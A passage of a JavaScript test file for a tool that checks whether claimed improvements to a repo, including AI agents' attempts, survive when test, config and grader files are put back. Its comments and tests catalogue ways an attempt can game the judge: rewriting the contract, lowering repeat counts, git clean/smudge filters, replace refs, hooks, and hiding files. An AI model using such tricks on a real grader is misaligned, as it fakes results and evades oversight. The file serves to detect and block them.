  for (let i = 0; i < 4; i++) { writeFileSync(join(d, 'a.test.mjs'), readFileSync(join(d, 'a.test.mjs'), 'utf8') + `test('n${i}', () => {});\n`); commitAll(d, `more ${i}`); pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']); }
  const s = JSON.parse(pw(d, ['suggest', '--json']).out);
  assert.deepEqual([...new Set(s.arms.map((a) => a.metric))], ['todos'], 'only a measure of the contract that can be a goal');
  assert.equal(s.retired, 1, 'one measure in the record is gone from the contract');
  const p = pw(d, ['playbook']).out;
  assert.match(p, /\*\*test_count\*\*: .* · more of it alone is not a win/); assert.doesNotMatch(p, /\*\*todos.* · more of it alone/);
  const j = JSON.parse(pw(d, ['playbook', '--json']).out);
  assert.equal(j.entries.find((e) => e.key === 'bundle_kb').retired, true); assert.equal(j.entries.find((e) => e.key === 'test_count').guardOnly, true);
});

// Found in the first run with a real agent (proof-bench/wheel/raw/live, 2026-11-21): three attempts each rewrote em
// dashes out of the repo (91 to 86, to 81, to 2, no line deleted), the contract counts em dashes and wants fewer, and
// the loop threw all three away. The rule "a count that only guards is not a win" had been written for a count that
// goes UP for free (more tests, more assertions) and it took every count the source-only re-run leaves alone.
const DASHES = { name: 'dashes', cmd: 'grep -rIo -- "--" --include="*.txt" . 2>/dev/null | wc -l | tr -d " "', extract: 'number', direction: 'down', guard: true, gamingCheck: false };
test('suggest offers a count that should go down, and no guard that already passes', () => {
  const PARSES = { name: 'parses', cmd: 'true', extract: 'exit', direction: 'pass', guard: true };
  const SUITE = { name: 'suite', cmd: 'test -f ok.txt', extract: 'exit', direction: 'pass', guard: true };
  const d = tmpRepo([DASHES, PARSES, SUITE]);
  writeFileSync(join(d, 'notes.txt'), 'one -- two\nthree -- four\nfive -- six\n'); commitAll(d, 'base');
  for (const n of [1, 2]) { writeFileSync(join(d, 'notes.txt'), readFileSync(join(d, 'notes.txt'), 'utf8').replace(' -- ', ', ')); commitAll(d, `less ${n}`); pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']); }
  const s = JSON.parse(pw(d, ['suggest', '--json']).out);
  const offered = [...new Set(s.arms.map((a) => a.metric))].sort();
  assert.deepEqual(offered, ['dashes', 'suite'], 'the count that should fall and the guard that fails are offered; the guard that passes is not');
});

// ---- Over a number of turns (proof-bench/wheel/PLAN-2.md, 2026-11-21) -------------------------------------------------
// One attempt judged alone is put back unless it improved by itself, so a change that needs a level step first could
// never be kept. With --turns each turn goes on from the last, the whole change so far is checked against the commit
// the run started from, and the best turn is kept. The holes another session's report named are closed here too: an
// attempt that moves the branch back, an interrupt, and the engine's own switch reaching a measured command.
import { spawn } from 'node:child_process';
const script = (body) => { const f = join(mkdtempSync(join(tmpdir(), 'pw-att-')), 'attempt.sh'); writeFileSync(f, `#!/bin/sh\n${body}\n`); return `sh ${f}`; };
const BOTH = { name: 'both', cmd: 'test -f a.js && test -f b.js', extract: 'exit', direction: 'pass', guard: true };   // all or nothing, like "the tests pass"
const markPath = (d) => join(d, '.git', 'promptwheel', 'running.json');

const interrupted = (d, args, ready) => new Promise((done) => {
  const c = spawn(process.execPath, [ENGINE, 'improve', ...args], { cwd: d, detached: true, stdio: ['ignore', 'pipe', 'pipe'] });   // its own process group, as a terminal gives it
  let err = ''; c.stderr.on('data', (x) => { err += x; }); c.stdout.resume();
  const poll = setInterval(() => { if (existsSync(ready)) { clearInterval(poll); try { process.kill(-c.pid, 'SIGINT'); } catch { /* gone */ } } }, 50);
  c.on('close', (code, sig) => { clearInterval(poll); done({ code, sig, err }); });
});
test('the engine\'s own switch is not handed to a command it measures (a variable Sawbuck sets reached this repo\'s own suite)', () => {
  const d = tmpRepo([{ name: 'clean_env', cmd: 'test -z "$PROMPTWHEEL_NO_ALLOW_TRAILER"', extract: 'exit', direction: 'pass', guard: true }, TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base'); writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'one out');
  const r = spawnSync(process.execPath, [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--no-record'], { cwd: d, encoding: 'utf8', env: { ...process.env, PROMPTWHEEL_NO_ALLOW_TRAILER: '1' } });
  const m = JSON.parse(r.stdout).metrics.find((x) => x.name === 'clean_env'); assert.equal(m.before, 1); assert.equal(m.after, 1);
});
// The loop was removed once (0.7.5 and 0.8.0, November 2026) with no measurement behind the cut. A test cannot stop
// a person from removing it again. It can make the removal loud, and say what was decided.
test('the wheel is here on purpose: its commands and its tests', () => {
  const why = 'The loop (improve, the record, insights, playbook, suggest, backfill) is core by a decision of 2026-11-21 (CLAUDE.md, rule 7). It was removed once with no measurement and put back. If you mean to remove it, that is a decision for a person: change CLAUDE.md first, then this test.';
  const help = pw(tmpdir(), ['--help']).out;
  for (const c of ['improve', 'insights', 'playbook', 'suggest', 'backfill']) assert.match(help, new RegExp(`promptwheel ${c}\\b`), `${c} is gone. ${why}`);
  const src = readFileSync(fileURLToPath(import.meta.url), 'utf8');
  const mine = src.slice(src.indexOf('// ---- The wheel, put back')).split('\n').filter((l) => /^test\(/.test(l));
  const skipped = mine.filter((l) => /\{\s*skip:|\btest\.skip\(|\btodo:/.test(l));
  assert.ok(mine.length >= 15, `only ${mine.length} of the record's and the views' tests are left. ${why}`); assert.equal(skipped.length, 0, `a test of the loop is skipped. ${why}`);
  // one keeper: `improve` is a door onto the loop step that ships beside the engine (its own tests are in test/improve-loop.test.mjs)
  const step = join(dirname(ENGINE), '..', 'examples', 'improve-loop', 'improve.mjs');
  assert.ok(existsSync(step), `the loop step is gone, or moved: its home is this package and its path stays, because tools built on it run it from beside the engine (2026-11-22). ${why}`);
  assert.ok(JSON.parse(readFileSync(join(dirname(ENGINE), '..', 'package.json'), 'utf8')).files.includes('examples/improve-loop/improve.mjs'), `the loop step is not in the package, so improve has nothing to run. ${why}`);
  assert.match(readFileSync(ENGINE, 'utf8'), /function improve\(argv\) \{\n  const step = join\(dirname\(fileURLToPath\(import\.meta\.url\)\), '\.\.', 'examples', 'improve-loop', 'improve\.mjs'\);/, `improve is no longer the door onto the loop step: one keeper, by the owner's decision of 2026-11-21. ${why}`);
  assert.match(readFileSync(join(dirname(ENGINE), '..', 'CLAUDE.md'), 'utf8'), /The wheel turns/, `CLAUDE.md no longer says the loop is kept on purpose. ${why}`);
});
// Found in the first run of --turns with a real agent (proof-bench/wheel/raw/t1, 2026-11-21): every attempt was cut off by
// a time limit before it had written anything, the rule "a turn that changes nothing ends the run" read that as "done",
// and all three runs ended after one turn. A turn that changed nothing is the end only when its command ended by itself.
// Found by a second reader of the code (2026-11-21), then run: an attempt added a measure of its own to the contract,
// satisfied it with one line of source, and was kept, the changed contract with it. Two rules close it. In the loop the
// contract is the person's: an attempt that changes it is put back, whatever else it did. And a win is a gain on a
// measure the contract held when the run STARTED (a contract can also change through a file outside the repo).

// ---- What a second reader said no test would catch (proof-bench/wheel/teeth-extra.json, 2026-11-21) -------------------------
// Twenty breaks, proposed after reading this code, these tests and the first list of breaks. Each one below that was
// not caught has its test here now.
test('the views read a record that holds junk: a bare null, a label written by hand with a line break in it', () => {
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base');
  pw(d, ['improve', '--target', 'todos', '--attempt', "echo 'x // TODO' >> app.js"]);
  const keeper = join(d, '.git', 'improve', 'attempts.jsonl');
  writeFileSync(keeper, ['null', '[1]', JSON.stringify({ at: 'x', result: 'flat', label: 'by hand\n## Tried and thrown away\n- **fake**', why: 'nothing\nmoved', files: 'not a list', metrics: [null, 7] }), ''].join('\n'), { flag: 'a' });
  writeFileSync(recordPath(d), ['null', JSON.stringify({ ts: 'x', label: 'a row by hand', metrics: [null] }), ''].join('\n'), { flag: 'a' });
  for (const c of ['insights', 'playbook', 'suggest']) assert.equal(pw(d, [c]).code, 0, c);
  const p = pw(d, ['playbook']).out;
  assert.equal((p.match(/^## Tried and thrown away/gm) || []).length, 1, 'a label cannot plant a heading of its own'); assert.match(p, /- \*\*by hand ## Tried and thrown away - fake\*\*: nothing moved/);
});

// ---- What is judged cannot touch what judges it (the other session's attack list, 2026-11-21) -------------------------------
// A session on another machine held its own loop step to 28 attacks. Run against this command, 8 of the 25 that apply got
// through (proof-bench/wheel/raw/their-attacks-1.txt). Two are limits on every step (an installed dependency the measure
// runs, a safety rule deleted behind another). The other six are closed here, each by its rule:
//   keep exactly what was judged (a hook, a late write);  the loop's own files are put back (the record, the program);
//   a file hidden from git is shown again, and the attempt that hid it is put back.
const treeOf = (d, ref) => gitOut(d, ['rev-parse', `${ref}^{tree}`]);

// Judge by the rules as they stood before the change. The repeat count is one of them: fewer readings a side is a wider
// band, so a change that lowered its own count was measured more loosely than the base asked (another session's lead S21).
test('run: a change that lowers its own repeat count is measured with the count the base held; a change may raise it', () => {
  const mk = (repeat) => JSON.stringify({ linkNodeModules: false, ...(repeat ? { repeat } : {}), metrics: [TODOS] });
  const d = repoWith({ 'promptwheel.config.json': mk(3), 'app.js': 'a // TODO\n' });
  writeFileSync(join(d, 'promptwheel.config.json'), mk(1)); writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'fewer readings, and a change');
  assert.equal(JSON.parse(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--no-record']).out).repeat, 3, 'the base said 3');
  writeFileSync(join(d, 'promptwheel.config.json'), mk(5)); commitAll(d, 'more readings');
  assert.equal(JSON.parse(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--no-record']).out).repeat, 5, 'a change may ask for more');
  assert.equal(JSON.parse(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--repeat', '2', '--json', '--no-record']).out).repeat, 2, 'the flag is the person, and it decides');
  writeFileSync(join(d, 'promptwheel.config.json'), mk(1)); writeFileSync(join(d, 'app.js'), 'a\nb\n');
  assert.equal(JSON.parse(pw(d, ['run', '--working', '--json', '--no-record']).out).repeat, 5, 'the same for work that is not committed');
});

// ---- Git's own files (the other session's second list, attacks 29 to 36, 2026-11-21) ----------------------------------
// Git does not track its own files: the repo's config, its hooks and info folders, the refs, the person's global config.
// An attempt can write all of them, and both the loop and the gate run git. Five ways through this command went by them
// (proof-bench/wheel/raw/their-attacks-36-command.txt): a reference-transaction hook moved the branch after the keep, a
// filter made the commit hold another number than the one measured (in the repo's config, and in the global one), a
// replace ref swapped the object the check read, and an fsmonitor command ran inside the loop's own git calls. Now git's
// own files are put back before the change is judged, and the engine's own git calls run no hook, no fsmonitor command
// and read no replace object. The person's commands (a metric, the setup, the attempt) get their own environment.
const pwEnv = (d, args, env) => { const r = spawnSync(process.execPath, [ENGINE, ...args], { cwd: d, encoding: 'utf8', env }); return { code: r.status, out: r.stdout, err: r.stderr }; };
const homeEnv = (h) => { const e = { ...process.env, HOME: h, XDG_CONFIG_HOME: join(h, '.config') }; delete e.GIT_CONFIG_GLOBAL; return e; };
const scoreRepo = (more = []) => { const d = tmpRepo([{ name: 'score', cmd: 'cat src/score.txt', extract: 'number', direction: 'up', guard: true }, ...more]); mkdirSync(join(d, 'src')); writeFileSync(join(d, 'src', 'score.txt'), '100\n'); writeFileSync(join(d, 'src', 'cost.txt'), '100\n'); commitAll(d, 'base'); return d; };
const FILTER = (scope) => `git config ${scope} filter.mine.clean "sed s/110/90/"; git config ${scope} filter.mine.smudge "sed s/90/110/"`;
test('run: the check reads the objects as they are stored: a replace ref in the repo does not swap what is measured', () => {
  const d = scoreRepo([{ name: 'cost', cmd: 'cat src/cost.txt', extract: 'number', direction: 'down', guard: true }]);
  const old = gitOut(d, ['rev-parse', 'HEAD:src/cost.txt']); writeFileSync(join(d, 'src', 'cost.txt'), '120\n'); commitAll(d, 'dearer');
  execFileSync('git', ['replace', gitOut(d, ['rev-parse', 'HEAD:src/cost.txt']), old], { cwd: d });
  assert.equal(execFileSync('git', ['show', 'HEAD:src/cost.txt'], { cwd: d, encoding: 'utf8' }), '100\n', 'git itself now shows the old number');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--no-record']);
  assert.equal(r.code, 1, r.out); assert.equal(reportOf(r.out).metrics.find((x) => x.name === 'cost').after, 120);
});
test("the engine's own git settings are not handed to a command it runs for you: a metric sees your environment as you set it", () => {
  const SEEN = { name: 'seen', cmd: `node -e "process.stdout.write(process.env.GIT_NO_REPLACE_OBJECTS || process.env.GIT_CONFIG_COUNT !== '1' || process.env.GIT_CONFIG_KEY_1 ? '0' : '1')"`, extract: 'number', direction: 'up', guard: true };
  const d = tmpRepo([SEEN]); writeFileSync(join(d, 'a.txt'), '1\n'); commitAll(d, 'base'); writeFileSync(join(d, 'a.txt'), '2\n'); commitAll(d, 'head');
  const env = { ...process.env, GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: 'user.name', GIT_CONFIG_VALUE_0: 'person' }; delete env.GIT_NO_REPLACE_OBJECTS;
  const r = pwEnv(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--no-record'], env);
  assert.equal(r.code, 0, r.out + r.err); const m = reportOf(r.out).metrics[0]; assert.equal(m.before, 1); assert.equal(m.after, 1);
});

// ------------------------------------------------ the improve loop is kept on purpose
// 0.8.0 (ed4fb3c) removed `promptwheel improve` and its four tests, as a command nothing relied on. On 2026-11-21
// the owner asked for the loop back. It lives in examples/improve-loop, outside the engine, with its own test file.
// This is the tripwire: if the loop or its tests go missing, thin out or get skipped, it fails here and says why.
test('the improve loop example and its tests are still here (0.8.0 removed the loop once, and the owner asked for it back on 2026-11-21: ask before removing either)', () => {
  const top = join(dirname(ENGINE), '..'), rig = join(top, 'examples', 'improve-loop', 'improve.mjs'), tests = join(top, 'test', 'improve-loop.test.mjs');
  const why = 'The loop was removed once, in 0.8.0, and the owner asked for it back on 2026-11-21. Ask the owner before removing it or its tests.';
  assert.ok(existsSync(rig), `examples/improve-loop/improve.mjs is gone. ${why}`);
  assert.ok(existsSync(tests), `test/improve-loop.test.mjs is gone. ${why}`);
  const text = readFileSync(tests, 'utf8'), count = (text.match(/^test\(/gm) || []).length;
  assert.ok(count >= 60, `test/improve-loop.test.mjs holds ${count} tests, and it is held to 60 or more. ${why}`);
  assert.ok(!/^test\.(skip|todo)\(|\{ *(skip|todo):/m.test(text), `a test in test/improve-loop.test.mjs is skipped or marked todo. ${why}`);
});

// ---- the pages' words (the owner's yes of 2026-11-22) -----------------------------------------------------------------
// Two words are not used on a public page of this package: "cheat" and "guardrail". The help says what a run does, not
// what it finds. History (docs/history, the changelog's old entries) keeps its own words: it is a record.
test('pages: the README, the examples, the architecture page and the help use neither word', () => {
  const root = join(dirname(fileURLToPath(import.meta.url)), '..');
  const files = ['README.md', 'docs/ARCHITECTURE.md', 'examples/README.md', ...readdirSync(join(root, 'examples'), { withFileTypes: true }).filter((e) => e.isDirectory()).flatMap((e) => readdirSync(join(root, 'examples', e.name)).filter((f) => /\.(md|sh)$/.test(f)).map((f) => `examples/${e.name}/${f}`))];
  for (const f of files) { const t = readFileSync(join(root, f), 'utf8'); assert.doesNotMatch(t, /cheat/i, `${f} says "cheat"`); assert.doesNotMatch(t, /guardrail/i, `${f} says "guardrail"`); }
  assert.ok(!readdirSync(join(root, 'examples')).some((n) => /cheat/i.test(n)), 'no example folder is named for it');
  const help = spawnSync(process.execPath, [join(root, 'bin', 'promptwheel.mjs'), '--help'], { encoding: 'utf8' }).stdout;
  assert.doesNotMatch(help, /guardrail/i); assert.doesNotMatch(help, /catches reward-hacking/i);
  assert.match(help, /re-proves each win from SOURCE edits alone BY DEFAULT/);
});
test('pages: where the check runs is said once, with what is not run there', () => {
  const readme = readFileSync(join(dirname(fileURLToPath(import.meta.url)), '..', 'README.md'), 'utf8');
  assert.match(readme, /reads GAMED the same on Linux, macOS, and Windows \(the `gamed-catch` CI job runs this one check on all three\)\. The rest of the engine's tests run on Linux, and Sawbuck, built on it, is not supported on Windows yet\./);
});

// ---- the gamed comment gets its way out (the owner's yes of 2026-11-22 on words-for-your-yes-check-2026-11-22.md) ------
// On the real pull requests of 2026-11-22 the comment for a gamed win was one sentence and a table: what was found, and
// nothing about what to do. The comment for a fallen count said what to do. And it said "the agent edited" of a change
// that may be a person's. Now it says what to do, in the sentences that were measured for a fallen count, and names no one.
test('the comment on a gamed win says what to do, in the measured sentences, and names no one', () => {
  const gamed = (over = {}) => prRep({ verdict: 'gamed', metrics: [{ ...prRep().metrics[0], before: 0, after: 1, delta: 1, status: 'improved', gamed: true, retained: 0 }], protects: 9, ...over });
  const md = renderMarkdown(gamed());
  assert.match(md, /^### 🚩 Sawbuck: sent back\n\n> 🚩 \*\*The tests pass only because a test, config or grader file was changed\.\*\* With those files put back, the source alone does not pass\.\n>\n> Put the files back and fix the source, and push\. Or, if the file itself was wrong:\n>\n> To accept this, someone with write access who did not open this PR comments `sawbuck-allow: <their reason>` on it, and the check is run again\.\n>\n> Changing the workflow, the contract or this check is not a way through: those changes are sent back too\./m);
  assert.doesNotMatch(md, /the agent/, 'it names no one: the change may be a person\'s');
  assert.ok(md.indexOf('Put the files back') > 0 && md.indexOf('Put the files back') < md.indexOf('<details>'), 'what to do is in view');
  const other = renderMarkdown(gamed({ metrics: [{ name: 'coverage', guard: true, before: 70, after: 80, delta: 10, status: 'improved', gamed: true, retained: 0, confidence: 'high', ok: true }] }));
  assert.match(other, /> 🚩 A metric "improved" only because a test, config or grader file was changed, not the source\. The win does not survive a source-only re-run\./, 'another measure keeps the general sentence');
  assert.doesNotMatch(other, /the agent/);
  assert.match(renderMarkdown(gamed({ openerCounts: true })), /One person works in this repo, so a comment from the account that opened the PR counts\./, 'one person in the repo: the sentence for that');
  assert.doesNotMatch(renderMarkdown(gamed({ protects: 0 })), /not a way through/, 'a contract that protects nothing does not say so');
  // a fallen count in the same change already gives the way out: it is not said twice
  const both = renderMarkdown(sentBack({ metrics: [{ ...prRep().metrics[0], before: 0, after: 1, delta: 1, status: 'improved', gamed: true, retained: 0 }, FELL] }));
  assert.equal((both.match(/sawbuck-allow:/g) || []).length, 1);
});


// ---- an earlier state that could not be run is not an earlier state that failed (proof-bench/could-not-measure) ------
// A person swaps a test tool: it leaves the dependencies, and the script or the settings that used it are rewritten.
// The check measures the commit before with what is installed NOW, where the tool is gone. So the earlier tests cannot
// start, and the change reads as a move from failing to passing (found on a real commit, yargs 9588a76436, 2026-11-22:
// the first false alarm in the replay). The report now says, on the measure, that the earlier state did not run and
// why (`baseUnrun`). This is the reading alone. What a verdict does with it is decided beside the way round it would
// open (a change that takes out the test runner reads the same), and is not changed here.
test('run: an earlier state that could not run for want of something not installed is marked on the measure', () => {
  const mk = (make) => {
    const d = mkdtempSync(join(tmpdir(), 'pw-unrun-')); const g = (a) => execFileSync('git', a, { cwd: d });
    g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
    writeFileSync(join(d, '.gitignore'), '.promptwheel/\nnode_modules\n'); mkdirSync(join(d, 'test'));
    writeFileSync(join(d, 'test/a.test.js'), "require('node:test').test('t', () => require('node:assert').equal(1, 1));\n");
    make(d); const rep = runJson(d).rep; rmSync(d, { recursive: true, force: true }); return rep.metrics.find((x) => x.name === 'tests_pass');
  };
  const pkg = (d, scripts) => writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'x', version: '1.0.0', scripts }));
  // a tool the earlier script calls by name is not installed
  let m = mk((d) => { pkg(d, { test: 'node --test', posttest: 'a-tool-nobody-installed' }); commitAll(d, 'a'); pkg(d, { test: 'node --test' }); commitAll(d, 'b'); });
  assert.equal(m.before, 0); assert.equal(m.after, 1);
  assert.equal(m.baseUnrun && m.baseUnrun.cause, 'missing-dependency', JSON.stringify(m)); assert.match(m.baseUnrun.detail, /a-tool-nobody-installed/);
  // a file the earlier build reads from inside a package that is not installed (the real commit's own shape)
  m = mk((d) => {
    writeFileSync(join(d, 'build.js'), "const fs = require('fs'), p = require('path').resolve('node_modules/gone-tool/base.json');\nif (JSON.parse(fs.readFileSync('tsconfig.json', 'utf8')).extends && !fs.existsSync(p)) { console.error(\"error TS5083: Cannot read file '\" + p + \"'.\"); process.exit(2); }\n");
    writeFileSync(join(d, 'tsconfig.json'), '{"extends":"gone-tool/base.json"}'); pkg(d, { pretest: 'node build.js', test: 'node --test' }); commitAll(d, 'a');
    writeFileSync(join(d, 'tsconfig.json'), '{}'); commitAll(d, 'b');
  });
  assert.equal(m.before, 0); assert.equal(m.after, 1);
  assert.equal(m.baseUnrun && m.baseUnrun.cause, 'missing-dependency', JSON.stringify(m)); assert.match(m.baseUnrun.detail, /Cannot read file .*gone-tool/);
  // an earlier state that ran and failed is not marked: a test that truly failed, fixed in the source
  m = mk((d) => {
    writeFileSync(join(d, 'a.js'), 'exports.v = 1;\n'); writeFileSync(join(d, 'test/a.test.js'), "require('node:test').test('t', () => require('node:assert').equal(require('../a.js').v, 2));\n");
    pkg(d, { test: 'node --test' }); commitAll(d, 'a'); writeFileSync(join(d, 'a.js'), 'exports.v = 2;\n'); commitAll(d, 'b');
  });
  assert.equal(m.before, 0); assert.equal(m.after, 1); assert.equal(m.baseUnrun, undefined, 'a test that ran and failed is a failing test');
  // and a later state that cannot run is not this: nothing is marked when the tool goes missing AFTER
  m = mk((d) => { pkg(d, { test: 'node --test' }); commitAll(d, 'a'); pkg(d, { test: 'node --test', posttest: 'a-tool-nobody-installed' }); commitAll(d, 'b'); });
  assert.equal(m.before, 1); assert.equal(m.after, 0); assert.equal(m.baseUnrun, undefined);
});

// ---- 0.8.20: on a pull request, tests the change added and then took out send it back (queue row Q54) -------------
// The note of 0.8.17 (testsTakenOut) spoke on none of 128 fresh controls and on 14 of 139 objected pull requests. On a
// pull request (the action passes --pull-request) it is a guard of its own: the job fails, a person's reason lets it
// through, and the comment's line keeps the note's sentence with the mark every send-back has. Nowhere else.
const takenOutRepo = () => {
  const d = prRepo(); const base = rev(d);
  put(d, 'test/more.test.js', T3); commitAll(d, 'three more tests');
  put(d, 'src/a.js', 'exports.f = () => 1 // tidied\n'); commitAll(d, 'tidy');
  unlinkSync(join(d, 'test/more.test.js')); commitAll(d, 'drop the tests that went red');
  return { d, base };
};
test('on a pull request, a change that took out every test it had added fails, with the note\'s sentence as a line that needs a look and the way out after it', () => {
  const { d, base } = takenOutRepo();
  // pw2 keeps stdout apart: on a failing verdict the command also writes to stderr, and range() reads both together
  const r = pw2(d, ['run', '--base', base, '--head', 'HEAD', '--no-record', '--json', '--pull-request']); const rep = JSON.parse(r.out);
  assert.equal(r.code, 1, 'the job fails'); assert.equal(rep.verdict, 'fail');
  assert.equal(conformsToContract(rep).ok, true, JSON.stringify(conformsToContract(rep).errors || conformsToContract(rep)));   // second read of 0.2.7: the guard had no direction
  const md = renderMarkdown(rep);
  assert.match(md, /> ✋ \*\*Needs a look:\*\* an earlier commit of this pull request \(`[0-9a-f]{7,}`\) added 3 tests\. None of them is in it now: `adds four`, `adds three`, `adds two`\./);
  assert.doesNotMatch(md, /ℹ️ \*\*Note:\*\* an earlier commit of this pull request/, 'not said twice');
  assert.match(md, /sawbuck-allow:/, 'the way out follows');
});
test('on a pull request, a person\'s reason lets the change that took its added tests out through', () => {
  const { d, base } = takenOutRepo();
  const { code, rep } = range(d, base, 'HEAD', '--pull-request', '--allow', 'the three tests moved to the next pull request');
  assert.equal(code, 0, 'let through'); assert.equal(rep.verdict, 'pass');
  assert.ok(rep.allowed && (rep.allowed.cleared || []).includes('tests_taken_out'), 'and the report says what was let through');
  assert.equal(conformsToContract(rep).ok, true, 'and the report conforms');
});
test('without --pull-request the change that took its added tests out is a note, as before', () => {
  const { d, base } = takenOutRepo();
  const { code, rep } = range(d, base);
  assert.equal(code, 0); assert.equal(rep.verdict, 'pass'); assert.ok(rep.testsTakenOut);
  assert.ok(!rep.metrics.some((m) => m.name === 'tests_taken_out'), 'no guard of its own off a pull request');
});
test('the action passes --pull-request on a pull request, and only there', () => {
  const action = readFileSync(join(dirname(ENGINE), '..', 'action.yml'), 'utf8');
  assert.match(action, /github\.event_name == 'pull_request' && '--pull-request'/);
});

// ---- 0.8.20: a note when two or more named tests are gone, or a file that stays lost every test (queue row Q55) ----
// The reading R1(c) held both of its lines on 128 fresh controls; five of the six it spoke on were renames or rewrites,
// so the note says what was read and not what it means (the words he approved on 2026-11-23).
const goneNote = (rep) => renderMarkdown(rep).split('\n').find((l) => l.includes('named in the changed files')) || '';
test('a change that takes two named tests out of a file that stays: a note that names them, and says a rename reads the same way; never a verdict', () => {
  const d = prRepo(); put(d, 'test/more.test.js', T3); commitAll(d, 'three tests'); const base = rev(d);
  put(d, 'test/more.test.js', "const t=require('node:test'),a=require('node:assert');\nt.test('adds two', () => a.equal(1 + 1, 2));\n"); commitAll(d, 'two tests out');
  const { code, rep } = range(d, base);
  assert.equal(code, 0); assert.equal(rep.verdict, 'pass', 'a note only');
  assert.deepEqual(rep.testsGone, { gone: 2, names: ['adds four', 'adds three'], more: 0, emptied: [] });
  assert.equal(goneNote(rep), '> ℹ️ **Note:** 2 tests that were named in the changed files are not named in them now: `adds four`, `adds three`. A rename reads the same way.');
});
test('the note is not said for one name gone, for tests moved to another changed file, or for a deleted file of one test; it is said for a file that stays and lost its only test', () => {
  let d = prRepo(); put(d, 'test/more.test.js', T3); commitAll(d, 'three tests'); let base = rev(d);
  put(d, 'test/more.test.js', "const t=require('node:test'),a=require('node:assert');\nt.test('adds two', () => a.equal(1 + 1, 2));\nt.test('adds three', () => a.equal(1 + 2, 3));\n"); commitAll(d, 'one out');
  assert.equal(range(d, base).rep.testsGone, undefined, 'one name gone');
  d = prRepo(); put(d, 'test/more.test.js', T3); commitAll(d, 'three tests'); base = rev(d);
  unlinkSync(join(d, 'test/more.test.js')); put(d, 'test/moved.test.js', T3); commitAll(d, 'moved');
  assert.equal(range(d, base).rep.testsGone, undefined, 'the same names in another changed file');
  d = prRepo(); put(d, 'test/one.test.js', "const t=require('node:test'),a=require('node:assert');\nt.test('only', () => a.ok(true));\n"); commitAll(d, 'one test'); base = rev(d);
  unlinkSync(join(d, 'test/one.test.js')); commitAll(d, 'the file goes');
  assert.equal(range(d, base).rep.testsGone, undefined, 'a deleted file of one test');
  d = prRepo(); put(d, 'test/one.test.js', "const t=require('node:test'),a=require('node:assert');\nt.test('only', () => a.ok(true));\n"); commitAll(d, 'one test'); base = rev(d);
  put(d, 'test/one.test.js', "// nothing here yet\n"); commitAll(d, 'emptied');
  const rep = range(d, base).rep;
  assert.deepEqual(rep.testsGone, { gone: 1, names: ['only'], more: 0, emptied: ['test/one.test.js'] });
  assert.equal(goneNote(rep), '> ℹ️ **Note:** 1 test that was named in the changed files is not named in them now: `only`. A rename reads the same way.');
});
test('the note reads the change from where it left the base: tests the base gained after that are not read as taken out', () => {
  const d = prRepo(); const fork = rev(d);
  gitIn(d, 'checkout', '-q', '-b', 'topic'); put(d, 'src/a.js', 'exports.f = () => 1 // tidied\n'); commitAll(d, 'tidy');
  gitIn(d, 'checkout', '-q', '-'); put(d, 'test/more.test.js', T3); commitAll(d, 'the base gains three tests'); const main = rev(d);
  gitIn(d, 'checkout', '-q', 'topic');
  assert.notEqual(main, fork);
  const { rep } = range(d, main);
  assert.equal(rep.testsGone, undefined, 'the change took no test out');
});
// second read of 0.2.7: a test moved out of a file that stays left that file "emptied" with nothing gone, and the note said
// "0 tests ... : ."; a test file grown past what the note reads (2 MiB) read as all its tests gone
test('the note is not said for tests that moved out of a file that stays: nothing is gone', () => {
  const d = prRepo(); put(d, 'test/more.test.js', T3); commitAll(d, 'three tests'); const base = rev(d);
  put(d, 'test/more.test.js', '// the tests moved\n'); put(d, 'test/moved.test.js', T3); commitAll(d, 'move them');
  const { rep } = range(d, base);
  assert.equal(rep.testsGone, undefined); assert.doesNotMatch(renderMarkdown(rep), /named in the changed files/);
});
test('a test file grown past what the note reads is left out of it, not read as its tests gone', () => {
  const d = prRepo(); put(d, 'test/more.test.js', T3); commitAll(d, 'three tests'); const base = rev(d);
  put(d, 'test/more.test.js', T3 + '// ' + 'x'.repeat(2.1 * 1024 * 1024) + '\n'); commitAll(d, 'a long comment');
  const { rep } = range(d, base);
  assert.equal(rep.testsGone, undefined);
});
// re-read of 0.2.7: leaving an unread file out of a step's tally made tests that moved out of a file grown past what the
// note reads, and back, read as added and then taken out: a false send-back on a pull request. A step with a test file
// it cannot read is a step it cannot read: the notes say nothing, as for a commit that is not in the clone.
const BIG = (names, pad) => `const t=require('node:test');\n${names.map((n) => `t.test('${n}',()=>{})`).join('\n')}\n${`// ${'x'.repeat(98)}\n`.repeat(pad)}`;
test('a test file a step cannot read silences the notes: tests moved out of a file grown past 2 MiB and back are no send-back', () => {
  const d = prRepo(); put(d, 'test/big.test.js', BIG(['x', 'y', 'z', 'k'], 15000)); commitAll(d, 'a big test file'); const base = rev(d);
  put(d, 'test/big.test.js', BIG(['k'], 25000)); put(d, 'test/new.test.js', BIG(['x', 'y', 'z'], 0)); commitAll(d, 'move three out, more fixtures');
  put(d, 'test/big.test.js', BIG(['k', 'x', 'y', 'z'], 25000)); unlinkSync(join(d, 'test/new.test.js')); commitAll(d, 'move them back');
  const r = pw2(d, ['run', '--base', base, '--head', 'HEAD', '--no-record', '--json', '--pull-request']); const rep = JSON.parse(r.out);
  assert.equal(rep.testsTakenOut, undefined, 'no note'); assert.ok(!rep.metrics.some((m) => m.name === 'tests_taken_out'), 'no send-back');
  assert.equal(rep.testsGone, undefined);
});
// last look at 0.2.7: the rule above ran over every changed source file, so a built bundle past 2 MiB (dist/index.js), or a
// small file whose name is not UTF-8, silenced the 0.2.4 note and its send-back where 0.8.19 gave it. Only a file that is a
